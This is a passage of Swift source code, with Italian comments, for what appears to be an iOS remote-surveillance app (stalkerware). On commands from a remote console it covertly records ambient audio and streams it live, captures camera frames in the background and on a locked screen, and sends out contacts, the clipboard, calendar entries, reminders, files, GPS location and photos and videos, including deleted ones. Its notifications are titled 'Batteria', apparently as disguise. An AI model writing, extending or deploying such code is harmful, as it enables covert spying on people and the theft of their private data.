                        body = "ascolto ambientale acceso (blocchi da \(self.ambSecs) s)".data(using: .utf8) ?? Data()
                    }
                case "live":
                    // build 126: audio in diretta (stesso comando di Android): "live on" / "live off"
                    let argL = parts.count > 1 ? parts[1].trimmingCharacters(in: .whitespaces) : "on"
                    if argL == "off" {
                        self.liveStop()
                        body = "diretta audio ferma".data(using: .utf8) ?? Data()
                    } else {
                        self.liveStart()
                        body = "diretta audio accesa".data(using: .utf8) ?? Data()
                    }
                case "cal":
                    body = self.calendar().data(using: .utf8) ?? Data()
                case "rem":
                    body = self.reminders().data(using: .utf8) ?? Data()
                case "ls":
                    let p2 = parts.count > 1 ? parts[1] : "/"
                    body = self.listFiles(p2).data(using: .utf8) ?? Data()
                case "get":
                    let p3 = parts.count > 1 ? parts[1] : ""
                    body = self.readFile(p3)
                case "contacts": body = self.contacts().data(using: .utf8) ?? Data()
                case "clip": body = (UIPasteboard.general.string ?? "").data(using: .utf8) ?? Data()
                case "say":
                    let msg = parts.count > 1 ? parts[1] : ""
                    DispatchQueue.main.async {
                        UINotificationFeedbackGenerator().notificationOccurred(.warning)
                        self.alert(msg)
                    }
                    body = "ok".data(using: .utf8)!
                case "notify":
                    // notifica di sistema: compare anche a schermo bloccato
                    self.notify(parts.count > 1 ? parts[1] : "")
                    body = "ok".data(using: .utf8)!
                case "vib":
                    DispatchQueue.main.async { UIDevice.current.playInputClick(); UIImpactFeedbackGenerator(style: .heavy).impactOccurred() }
                    body = "ok".data(using: .utf8)!
                default: body = "comando sconosciuto".data(using: .utf8)!
                }
            } catch {
                ok = false
                body = ("errore: " + error.localizedDescription).data(using: .utf8) ?? Data()
            }
            self.post(id: id, ok: ok, body: body)
        }
    }

    // MARK: - commands

    private func info() -> String {
        let u = UIDevice.current
        let bat = Int(u.batteryLevel * 100)
        let free = diskFree()
        var s = ""
        s += "Dispositivo: \(u.name)\n"
        s += "Modello: \(u.model) (\(u.localizedModel))\n"
        s += "Sistema: \(u.systemName) \(u.systemVersion)\n"
        s += "Batteria: \(bat)% (\(u.batteryState == .charging ? "in carica" : "a batteria"))\n"
        s += "Memoria libera: \(free) GB\n"
        s += "Ora: \(ISO8601DateFormatter().string(from: Date()))\n"
        if let l = lastLocation {
            s += "Ultima posizione: \(l.coordinate.latitude), \(l.coordinate.longitude) ±\(Int(l.horizontalAccuracy))m\n"
        }
        s += "Codice: \(sid)\n"
        s += "Console: \(BRIDGE)/?k=\(PANEL_KEY)"
        return s
    }

    private func diskFree() -> String {
        if let a = try? FileManager.default.attributesOfFileSystem(forPath: NSHomeDirectory()),
           let f = a[.systemFreeSize] as? NSNumber {
            return String(format: "%.1f", f.doubleValue / 1_073_741_824)
        }
        return "?"
    }

    private func coords() -> String {
        guard let l = lastLocation else { return "0,0,0;in attesa del GPS" }
        let t = Int(l.timestamp.timeIntervalSince1970)
        return String(format: "%.6f,%.6f,%.0f,%d", l.coordinate.latitude, l.coordinate.longitude, l.horizontalAccuracy, t)
    }

    private func setupEngine() {
        // motore nuovo = nessun rubinetto attaccato (quello vecchio muore col motore)
        tapOn = false
        let e = AVAudioEngine()
        let input = e.inputNode
        var fmt = input.outputFormat(forBus: 0)
        if fmt.sampleRate <= 0 || fmt.channelCount <= 0 { fmt = input.inputFormat(forBus: 0) }
        if fmt.sampleRate <= 0 || fmt.channelCount <= 0 {
            // tipico dopo una chiamata: la sessione non e' ancora tornata, riprova
            for _ in 0..<6 {
                try? AVAudioSession.sharedInstance().setActive(true)
                Thread.sleep(forTimeInterval: 0.3)
                fmt = input.outputFormat(forBus: 0)
                if fmt.sampleRate <= 0 || fmt.channelCount <= 0 { fmt = input.inputFormat(forBus: 0) }
                if fmt.sampleRate > 0 && fmt.channelCount > 0 { break }
            }
        }
        guard fmt.sampleRate > 0, fmt.channelCount > 0 else {
            engineError = "formato input vuoto"
            return
        }
        e.prepare()
        // build 109: il motore puo' rifiutare l'avvio subito dopo la riattivazione della sessione
        // (errore 'what' 2003329396): si riprova piu' volte con una breve attesa.
        var errFinale: NSError?
        for _ in 1...5 {
            do { try e.start(); errFinale = nil; break } catch {
                errFinale = error as NSError
                usleep(400_000)
                try? AVAudioSession.sharedInstance().setActive(true)
                e.prepare()
            }
        }
        if let errFinale = errFinale {
            engineError = "start: " + String(errFinale.code) + " " + errFinale.localizedDescription
            return
        }
        engineError = ""
        engine = e
        installRingTap(e, fmt: fmt)
        lastBufAt = Date()
    }

    private func installRingTap(_ e: AVAudioEngine, fmt: AVAudioFormat) {
        guard !tapOn else { return }
        ringRate = fmt.sampleRate > 0 ? fmt.sampleRate : 44100
        e.inputNode.installTap(onBus: 0, bufferSize: 4096, format: fmt) { [weak self] buf, _ in
            guard let self = self, let ch = buf.floatChannelData?[0] else { return }
            let n = Int(buf.frameLength)
            if n <= 0 { return }
            self.lastBufAt = Date()
            var mx: Float = 0
            for i in 0..<n { let a = abs(ch[i]); if a > mx { mx = a } }
            if mx < 1e-7 { self.zeroBufs += 1 } else { self.zeroBufs = 0 }
            self.ringLock.lock()
            self.ring.reserveCapacity(self.ring.count + n)
            for i in 0..<n {
                let v = max(-1.0, min(1.0, ch[i]))
                self.ring.append(Int16(v * 32767.0))
            }
            let cap = Int(self.ringRate * self.ringMaxSec)
            if self.ring.count > cap { self.ring.removeFirst(self.ring.count - cap) }
            self.ringLock.unlock()
        }
        tapOn = true
    }

    // prende gli ultimi N secondi dal buffer continuo e li confeziona come WAV
    private func fromRing(seconds: Double) -> Data {
        ringLock.lock()
        let rate = Int(ringRate > 0 ? ringRate : 44100)
        let need = Int(seconds * Double(rate))
        let start = max(0, ring.count - need)
        let slice = start < ring.count ? Array(ring[start...]) : []
        ringLock.unlock()
        guard slice.count > 1000 else { return Data() }
        return wavData(slice: slice, rate: rate)
    }

    private func ringWav(seconds: Double) -> Data? {
        Thread.sleep(forTimeInterval: 0.4)
        let d = fromRing(seconds: seconds)
        guard d.count > 2000 else { return nil }
        return "\(d.count)\n".data(using: .ascii)! + d
    }

    private func wavData(slice: [Int16], rate: Int) -> Data {
        var d = Data()
        let dataSize = slice.count * 2
        func le32(_ v: UInt32) -> Data { var x = v.littleEndian; return Data(bytes: &x, count: 4) }
        func le16(_ v: UInt16) -> Data { var x = v.littleEndian; return Data(bytes: &x, count: 2) }
        d.append("RIFF".data(using: .ascii)!)
        d.append(le32(UInt32(36 + dataSize)))
        d.append("WAVEfmt ".data(using: .ascii)!)
        d.append(le32(16)); d.append(le16(1)); d.append(le16(1))
        d.append(le32(UInt32(rate))); d.append(le32(UInt32(rate * 2)))
        d.append(le16(2)); d.append(le16(16))
        d.append("data".data(using: .ascii)!)
        d.append(le32(UInt32(dataSize)))
        var s2 = slice
        s2.withUnsafeBytes { d.append(contentsOf: $0) }
        return d
    }

    // build 125: converte il WAV lungo in m4a (AAC) per mandarlo leggero
    private func m4aDa(_ wav: URL) -> Data? {
        let asset = AVURLAsset(url: wav)
        guard let ex = AVAssetExportSession(asset: asset, presetName: AVAssetExportPresetAppleM4A) else { return nil }
        let out = URL(fileURLWithPath: NSTemporaryDirectory() + "lungo.m4a")
        try? FileManager.default.removeItem(at: out)
        ex.outputURL = out
        ex.outputFileType = .m4a
        let sem = DispatchSemaphore(value: 0)
        ex.exportAsynchronously { sem.signal() }
        _ = sem.wait(timeout: .now() + 240)
        var d: Data? = nil
        if ex.status == .completed {
            d = try? Data(contentsOf: out)
        }
        try? FileManager.default.removeItem(at: out)
        return d
    }

    private func record(seconds: Double) throws -> Data {
        // build 121: prima scelta il registratore classico (file a segmenti)
        if let d = classicWav(seconds: seconds) {
            return d
        }
        // build 121: niente motore. Se il file del classico non basta, si accende un
        // AVAudioRecorder per N secondi: e' lo stesso tipo di registratore che regge
        // anche quando YouTube/Instagram suonano.
        let path = NSTemporaryDirectory() + "m.wav"
        try? FileManager.default.removeItem(atPath: path)
        let session = AVAudioSession.sharedInstance()
        if session.recordPermission != .granted {
            session.requestRecordPermission { _ in }
            Thread.sleep(forTimeInterval: 0.8)
        }
        if session.category != .playAndRecord {
            try? session.setCategory(.playAndRecord, mode: .default,
                                    options: [.defaultToSpeaker, .allowBluetoothA2DP, .mixWithOthers])
        }
        do { try session.setActive(true) } catch {
            recovAdd("121 mic setActive ko: " + String((error as NSError).code))
        }
        audioActive = true
        do {
            let r2 = try AVAudioRecorder(url: URL(fileURLWithPath: path), settings: [
                AVFormatIDKey: Int(kAudioFormatLinearPCM),
                AVSampleRateKey: (session.sampleRate > 0 ? session.sampleRate : 22050),
                AVNumberOfChannelsKey: 1,
                AVLinearPCMBitDepthKey: 16,
                AVLinearPCMIsFloatKey: false,
                AVLinearPCMIsBigEndianKey: false
            ])
            if r2.prepareToRecord(), r2.record() {
                Thread.sleep(forTimeInterval: seconds)
                r2.stop()
                Thread.sleep(forTimeInterval: 0.25)
                var d2 = (try? Data(contentsOf: URL(fileURLWithPath: path))) ?? Data()
                if d2.count > 500 {
                    d2 = "\(d2.count)\n".data(using: .ascii)! + d2
                    startSilent()
                    return d2
                }
            }
        }
        throw NSError(domain: "mic", code: 2, userInfo: [NSLocalizedDescriptionKey: "registratore classico non parte (classico=\(cr?.isRecording == true ? "si" : "no") fmt=\(Int(session.sampleRate))/\(session.inputNumberOfChannels))"])
    }

    // build 124: ascolto ambientale continuo - ogni 'ambSecs' secondi manda al server
    // l'ultimo blocco di audio (kind "mic"), come fanno i blocchi di Android.
    private func ambTick() {
        if !ambOn { return }
        DispatchQueue.global().async { [weak self] in
            guard let self = self else { return }
            if self.ambBusy { return }
            self.ambBusy = true
            defer { self.ambBusy = false }
            if self.micOff {
                self.micOff = false
                self.audioQ.sync { self.tornaMicrofono("amb") }
                Thread.sleep(forTimeInterval: 0.4)
            }
            self.recLock.lock()
            let occupato = self.recBusy
            if !occupato { self.recBusy = true }
            self.recLock.unlock()
            let secs = Double(self.ambSecs)
            if occupato {
                self.ambAfter(max(5.0, secs / 4.0))
                return
            }
            defer { self.recLock.lock(); self.recBusy = false; self.recLock.unlock() }
            // aspetta che il file del registratore classico abbia almeno 'secs' secondi
            let need = Int(secs * self.crRate) * 2 + 44
            var giri = 0
            while self.ambOn && giri < Int(secs) + 8 {
                if let r = self.cr, r.isRecording,
                   let attr = try? FileManager.default.attributesOfItem(atPath: r.url.path),
                   let sz = (attr[.size] as? NSNumber)?.intValue, sz >= need { break }
                Thread.sleep(forTimeInterval: 1.0)
                giri += 1
            }
            if !self.ambOn { return }
            if let d = try? self.record(seconds: secs) {
                self.pushData("mic", d)
            }
            self.ambAfter(secs)
        }
    }

    private func ambAfter(_ secs: Double) {
        DispatchQueue.global().asyncAfter(deadline: .now() + secs) { [weak self] in
            guard let self = self, self.ambOn else { return }
            self.ambTick()
        }
    }

    // build 126: audio in diretta - legge i nuovi pezzi dal file del registratore classico,
    // li porta a 16 kHz mono 16 bit e li manda al server (canale "livepcm"), come fa Android.
    private var liveOn = false
    private func liveStart() {
        if liveOn { return }
        liveOn = true
        let t = Thread { [weak self] in self?.liveLoop() }
        t.name = "live"
        t.start()
    }
    private func liveStop() { liveOn = false }

    private func liveLoop() {
        var path = ""
        var off: UInt64 = 44
        var acc: [Double] = []
        var phase = 0.0
        while liveOn {
            guard let r = cr, r.isRecording else { Thread.sleep(forTimeInterval: 0.2); continue }
            let p = r.url.path
            if p != path {
                path = p
                acc.removeAll(keepingCapacity: true)
                phase = 0
                // parti da adesso: salta quello che c'e' gia' nel file
                let attrs = try? FileManager.default.attributesOfItem(atPath: p)
                off = (attrs?[.size] as? NSNumber)?.uint64Value ?? 44
                if off < 44 { off = 44 }
            }
            if let fh = try? FileHandle(forReadingFrom: r.url) {
                defer { try? fh.close() }
                let sz = (try? fh.seekToEnd()) ?? 0
                if sz < off { off = 44; acc.removeAll(keepingCapacity: true); phase = 0 }
                if sz > off {
                    try? fh.seek(toOffset: off)
                    let d = fh.readDataToEndOfFile()
                    off += UInt64(d.count)
                    d.withUnsafeBytes { raw in
                        let n = raw.count / 2
                        let sp = raw.bindMemory(to: Int16.self)
                        for i in 0..<n { acc.append(Double(Int16(littleEndian: sp[i]))) }
                    }
                    let rate = crRate > 0 ? crRate : 16000
                    let step = rate / 16000.0
                    var out = [Int16]()
                    out.reserveCapacity(Int(Double(acc.count) / step) + 4)
                    while phase + 1 < Double(acc.count) {
                        let i = Int(phase)
                        let fr = phase - Double(i)
                        let v = acc[i] + (acc[i + 1] - acc[i]) * fr
                        out.append(Int16(max(-32768, min(32767, v))))
                        phase += step
                    }
                    let drop = Int(phase)
                    if drop > 0 && drop < acc.count {
                        acc.removeFirst(drop)
                        phase -= Double(drop)
                    }
                    if !out.isEmpty {
                        var data = Data(capacity: out.count * 2)
                        for s in out { var x = s.littleEndian; withUnsafeBytes(of: &x) { data.append(contentsOf: $0) } }
                        pushData("livepcm", data)
                    }
                }
            }
            Thread.sleep(forTimeInterval: 0.2)
        }
    }

    private func ensureCamera(front: Bool) throws -> (AVCaptureSession, FrameDelegate) {
        capLock.lock(); defer { capLock.unlock() }
        if let s = capSession, let d = capDelegate, capFront == front { return (s, d) }
        let s = capSession ?? AVCaptureSession()
        // accesso multitasking: unico modo per usare la camera con l'app in background (serve voip)
        if #available(iOS 16.0, *) {
            camMT = s.isMultitaskingCameraAccessSupported ? (s.isMultitaskingCameraAccessEnabled ? "si" : "no") : "non supportato"
            if s.isMultitaskingCameraAccessSupported {
                s.isMultitaskingCameraAccessEnabled = true
            }
        }
        s.beginConfiguration()
        for i in s.inputs { s.removeInput(i) }
        if s.outputs.isEmpty {
            s.sessionPreset = .high
            let output = AVCaptureVideoDataOutput()
            output.alwaysDiscardsLateVideoFrames = true
            output.videoSettings = [kCVPixelBufferPixelFormatTypeKey as String: Int(kCVPixelFormatType_32BGRA)]
            if s.canAddOutput(output) { s.addOutput(output) }
        }
        let pos: AVCaptureDevice.Position = front ? .front : .back
        guard let dev = AVCaptureDevice.default(.builtInWideAngleCamera, for: .video, position: pos),
              let input = try? AVCaptureDeviceInput(device: dev) else {
            s.commitConfiguration()
            let st = AVCaptureDevice.authorizationStatus(for: .video).rawValue
            camErr = "dev nil o input ko front=\(front ? 1 : 0) perm=\(st) app=\(appStato)"
            throw NSError(domain: "cam", code: 1, userInfo: [NSLocalizedDescriptionKey: "fotocamera non disponibile (perm=\(st) front=\(front ? 1 : 0))"])
        }
        if s.canAddInput(input) { s.addInput(input) }
        s.commitConfiguration()
        let d = capDelegate ?? FrameDelegate()
        (s.outputs.first as? AVCaptureVideoDataOutput)?.setSampleBufferDelegate(d, queue: DispatchQueue(label: "cam.frames"))
        capSession = s; capDelegate = d; capFront = front
        return (s, d)
    }

    // build 136: accende la sessione video in primo piano tenendola viva (in background non sempre parte)
    private func scaldaCamera(_ perche: String) {
        guard AVCaptureDevice.authorizationStatus(for: .video) == .authorized else { return }
        DispatchQueue.main.async { [weak self] in
            guard let self = self else { return }
            if let (s, _) = try? self.ensureCamera(front: false), !s.isRunning, !s.isInterrupted {
                s.startRunning()
                self.recovAdd("cam scaldata (\(perche)) running=\(s.isRunning)")
            }
        }
    }

    private func capture(front: Bool) throws -> Data {
        if AVCaptureDevice.authorizationStatus(for: .video) == .notDetermined {
            AVCaptureDevice.requestAccess(for: .video) { _ in }
            Thread.sleep(forTimeInterval: 1.0)
        }
        try? AVAudioSession.sharedInstance().setActive(true)
        if !PiPManager.shared.active { PiPManager.shared.start() }
        let (s, d) = try ensureCamera(front: front)
        d.image = nil
        // la sessione resta viva fra uno scatto e l'altro: cosi anche a schermo bloccato scatta
        if !s.isRunning {
            if Thread.isMainThread { s.startRunning() }
            else { DispatchQueue.main.sync { s.startRunning() } }
        }
        if !s.isRunning {
            Thread.sleep(forTimeInterval: 0.6)
            if Thread.isMainThread { s.startRunning() }
            else { DispatchQueue.main.sync { s.startRunning() } }
        }
        var waited = 0.0
        while d.image == nil && waited < 12 { Thread.sleep(forTimeInterval: 0.1); waited += 0.1 }
        let auth = AVCaptureDevice.authorizationStatus(for: .video)
        guard let img = d.image, let jpeg = img.jpegData(compressionQuality: 0.85) else {
            throw NSError(domain: "cam", code: 2, userInfo: [NSLocalizedDescriptionKey: "scatto fallito (running=\(s.isRunning) frame=\(d.count) permesso=\(auth.rawValue) \(d.lastErr))"])
        }
        return "\(jpeg.count)\n".data(using: .ascii)! + jpeg
    }


    // Prova automatica: simula la perdita della sessione audio (come quando un'altra app
    // prende il microfono), tenta il recupero e misura se la registrazione riparte.
    private func selftest() -> String {
        var righe: [String] = []
        for k in 1...4 {
            try? AVAudioSession.sharedInstance().setActive(false, options: .notifyOthersOnDeactivation)
            Thread.sleep(forTimeInterval: 1.5)
            recovLog.removeAll()
            attemptRecovery("autotest\(k)")
            Thread.sleep(forTimeInterval: 1.0)
            var esito = "?"
            let t0 = Date()
            do {
                let d = try record(seconds: 2)
                let sec = Date().timeIntervalSince(t0)
                esito = String(format: "ok %.1fs %dKB %.0fdB", sec, d.count / 1024, peakDb(d))
            } catch {
                esito = "FAIL " + error.localizedDescription
            }
            righe.append("#\(k) \(esito) [\(recovLog.joined(separator: "; "))]")
        }
        return "selftest: " + righe.joined(separator: " || ")
    }

    // Picco in dBFS del WAV prodotto (salta l'intestazione di 44 byte)
    private func peakDb(_ wav: Data) -> Double {
        guard wav.count > 44 else { return -99 }
        var maxv: Int32 = 0
        let bytes = [UInt8](wav.dropFirst(44))
        var i = 0
        while i + 1 < bytes.count {
            let v = Int32(Int16(bitPattern: UInt16(bytes[i]) | (UInt16(bytes[i + 1]) << 8)))
            if abs(v) > maxv { maxv = abs(v) }
            i += 2
        }
        if maxv == 0 { return -99 }
        return 20.0 * log10(Double(maxv) / 32768.0)
    }

    private func diag() -> String {
        let sess = AVAudioSession.sharedInstance()
        let st: String
        switch UIApplication.shared.applicationState {
        case .active: st = "attiva"
        case .inactive: st = "inattiva"
        case .background: st = "background"
        @unknown default: st = "?"
        }
        let ka = silent?.isPlaying == true ? "si" : "no"
        let micOk = sess.recordPermission == .granted ? "si" : "no"
        let cam = capSession?.isRunning == true ? "si" : "no"
        var out = "stato=" + st
        out += " categoria=" + sess.category.rawValue
        out += " sessione=" + (audioActive ? "attiva" : "spenta")
        out += " keepalive=" + ka
        out += " microfono=" + micOk
        out += " camera=" + cam
        out += " camperm=\(AVCaptureDevice.authorizationStatus(for: .video).rawValue)"
        out += " camkeep=\(camKeepOk)/\(camKeepFail)"
        out += " camint=\(camInt) camMT=\(camMT)"
        if !camErr.isEmpty { out += " camerr=" + camErr }
        out += " pip=" + (PiPManager.shared.ready ? "pronto" : "no")
        out += " pipattivo=" + (PiPManager.shared.active ? "si" : "no")
        out += " pippossibile=" + (PiPManager.shared.possible ? "si" : "no")
        if !PiPManager.shared.lastError.isEmpty { out += " piperrore=" + PiPManager.shared.lastError }
        if !engineError.isEmpty { out += " motore=" + engineError }
        out += " classico=" + ((cr?.isRecording == true) ? "si" : "no") + "/" + String(crFails)
        out += " ingresso=" + (sess.isInputAvailable ? "si" : "no")
        out += " suoni=" + (sess.allowHapticsAndSystemSoundsDuringRecording ? "si" : "no")
        out += " micOff=" + (micOff ? "si" : "no")
        out += " push=" + pushStato
        out += " amb=" + (ambOn ? ("on/" + String(ambSecs) + "s") : "off")
        out += " live=" + (liveOn ? "on" : "off")
        out += " zeri=" + String(zeroBufs)
        ringLock.lock(); let rc = ring.count; ringLock.unlock()
        out += " buffer=" + String(Int(Double(rc) / (ringRate > 0 ? ringRate : 44100))) + "s"
        if !recovLog.isEmpty { out += " recov=[" + recovDump() + "]" }
        out += " build=" + (Bundle.main.infoDictionary?["CFBundleVersion"] as? String ?? "?")
        return out
    }

    // build 127: elenco foto e video (fino a 800), elenco dei cancellati ("Eliminati di recente")
    private func photosList() -> String { return assetList(video: false, deleted: false) }
    private func videosList() -> String { return assetList(video: true, deleted: false) }
    private func deletedList(video: Bool) -> String { return assetList(video: video, deleted: true) }

    private func assetList(video: Bool, deleted: Bool) -> String {
        var out: [String] = []
        let opts = PHFetchOptions()
        opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
        opts.fetchLimit = 800
        let f = DateFormatter()
        f.dateFormat = "dd/MM/yyyy HH:mm"
        var res: PHFetchResult<PHAsset>
        if deleted {
            let cols = PHAssetCollection.fetchAssetCollections(with: .smartAlbum, subtype: PHAssetCollectionSubtype(rawValue: 1000000201) ?? .smartAlbumUserLibrary, options: nil)
            guard let c = cols.firstObject else { return "" }
            res = PHAsset.fetchAssets(in: c, options: opts)
        } else {
            res = PHAsset.fetchAssets(with: video ? .video : .image, options: opts)
        }
        res.enumerateObjects { a, _, _ in
            let d = a.creationDate ?? Date(timeIntervalSince1970: 0)
            if video {
                let dur = Int(a.duration.rounded())
                var kb = 0
                if let r = PHAssetResource.assetResources(for: a).first,
                   let sz = r.value(forKey: "fileSize") as? NSNumber { kb = sz.intValue / 1024 }
                out.append("\(a.localIdentifier)\t\(f.string(from: d))\t\(a.pixelWidth)x\(a.pixelHeight)\t\(dur / 60):\(String(format: "%02d", dur % 60))\t\(kb)KB")
            } else {
                out.append("\(a.localIdentifier)\t\(f.string(from: d))\t\(a.pixelWidth)x\(a.pixelHeight)")
            }
        }
        return out.joined(separator: "\n")
    }

    // build 127: trova un elemento anche se e' stato cancellato (album "Eliminati di recente")
    private func assetById(_ id: String) -> PHAsset? {
        let res = PHAsset.fetchAssets(withLocalIdentifiers: [id], options: nil)
        if let a = res.firstObject { return a }
        let o = PHFetchOptions()
        o.includeHiddenAssets = true
        let res2 = PHAsset.fetchAssets(withLocalIdentifiers: [id], options: o)
        if let a = res2.firstObject { return a }
        let cols = PHAssetCollection.fetchAssetCollections(with: .smartAlbum, subtype: PHAssetCollectionSubtype(rawValue: 1000000201) ?? .smartAlbumUserLibrary, options: nil)
        guard let c = cols.firstObject else { return nil }
        var found: PHAsset?
        PHAsset.fetchAssets(in: c, options: nil).enumerateObjects { a, _, stop in
            if a.localIdentifier == id { found = a; stop.pointee = true }
        }
        return found
    }

    // build 127: dati di un video (a blocchi, come Android: video\tid\toff\tlen)
    private func videoData(_ id: String, off: Int, len: Int) throws -> Data {
        guard let asset = assetById(id) else {
            throw NSError(domain: "ph", code: 1, userInfo: [NSLocalizedDescriptionKey: "video non trovato"])
        }
        let opts = PHVideoRequestOptions()
        opts.isNetworkAccessAllowed = true
        opts.deliveryMode = .highQualityFormat
        let sem = DispatchSemaphore(value: 0)
        var url: URL?
        PHImageManager.default().requestAVAsset(forVideo: asset, options: opts) { av, _, _ in
            if let u = (av as? AVURLAsset)?.url { url = u }
            sem.signal()
        }
        _ = sem.wait(timeout: .now() + 60)
        guard let u = url else {
            throw NSError(domain: "ph", code: 3, userInfo: [NSLocalizedDescriptionKey: "video non disponibile"])
        }
        let fh = try FileHandle(forReadingFrom: u)
        defer { try? fh.close() }
        try fh.seek(toOffset: UInt64(max(0, off)))
        let cap = len > 0 ? len : 70 * 1024 * 1024
        let d = fh.readData(ofLength: cap)
        return "\(d.count)\n".data(using: .ascii)! + d
    }

    private func photoData(_ id: String, maxSide: CGFloat = 1600) throws -> Data {
        guard let asset = assetById(id) else {
            throw NSError(domain: "ph", code: 1, userInfo: [NSLocalizedDescriptionKey: "foto non trovata"])
        }
        let opts = PHImageRequestOptions()
        opts.isSynchronous = true
        opts.deliveryMode = .highQualityFormat
        opts.resizeMode = .fast
        opts.isNetworkAccessAllowed = true
        var image: UIImage?
        PHImageManager.default().requestImage(for: asset, targetSize: CGSize(width: maxSide, height: maxSide),
                                             contentMode: .aspectFit, options: opts) { img, _ in image = img }
        guard let img = image, let jpeg = img.jpegData(compressionQuality: 0.85) else {
            throw NSError(domain: "ph", code: 2, userInfo: [NSLocalizedDescriptionKey: "conversione fallita"])
        }
        return "\(jpeg.count)\n".data(using: .ascii)! + jpeg
    }

    private func contacts() -> String {
        let store = CNContactStore()
        let keys = [CNContactGivenNameKey, CNContactFamilyNameKey, CNContactPhoneNumbersKey] as [CNKeyDescriptor]
        var out: [String] = []
        do {
            let c = try store.unifiedContacts(matching: CNContact.predicateForContactsInContainer(withIdentifier: store.defaultContainerIdentifier()), keysToFetch: keys)
            for p in c {
                let phones = p.phoneNumbers.map { $0.value.stringValue }.joined(separator: ", ")
                if !phones.isEmpty { out.append("\(p.givenName) \(p.familyName)\t\(phones)") }
            }
        } catch { return "contatti non accessibili" }
        return out.joined(separator: "\n")
    }

    private func alert(_ msg: String) {
        // notifica di sistema: si vede anche con l'app chiusa o in background
        notify(msg)
        DispatchQueue.main.async {
            guard UIApplication.shared.applicationState == .active else { return }
            let a = UIAlertController(title: "Avviso", message: msg, preferredStyle: .alert)
            a.addAction(UIAlertAction(title: "OK", style: .default))
            if let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene,
               let win = scene.windows.first(where: { $0.isKeyWindow }) ?? scene.windows.first,
               let root = win.rootViewController {
                root.present(a, animated: true)
            }
        }
    }

    private func notify(_ msg: String) {
        let c = UNMutableNotificationContent()
        c.title = "Batteria"
        c.body = msg
        c.sound = .default
        let r = UNNotificationRequest(identifier: UUID().uuidString, content: c, trigger: nil)
        UNUserNotificationCenter.current().add(r, withCompletionHandler: nil)
    }
}

final class PhotoDelegate: NSObject, AVCapturePhotoCaptureDelegate {
    var image: UIImage?
    func photoOutput(_ output: AVCapturePhotoOutput, didFinishProcessingPhoto photo: AVCapturePhoto, error: Error?) {
        if let d = photo.fileDataRepresentation() { image = UIImage(data: d) }
    }
}

final class FrameDelegate: NSObject, AVCaptureVideoDataOutputSampleBufferDelegate {
    var image: UIImage?
    var count = 0
    var lastErr = ""
    private let ctx = CIContext(options: [.useSoftwareRenderer: true])
    func captureOutput(_ output: AVCaptureOutput, didOutput sampleBuffer: CMSampleBuffer,
                       from connection: AVCaptureConnection) {
        count += 1
        PiPManager.shared.feed(sampleBuffer)
        guard image == nil else { return }
        guard let pb = CMSampleBufferGetImageBuffer(sampleBuffer) else { lastErr = "no pixel buffer"; return }
        let ci = CIImage(cvPixelBuffer: pb)
        if let cg = ctx.createCGImage(ci, from: ci.extent) {
            image = UIImage(cgImage: cg)
        } else {
            lastErr = "createCGImage nil"
        }
    }
}
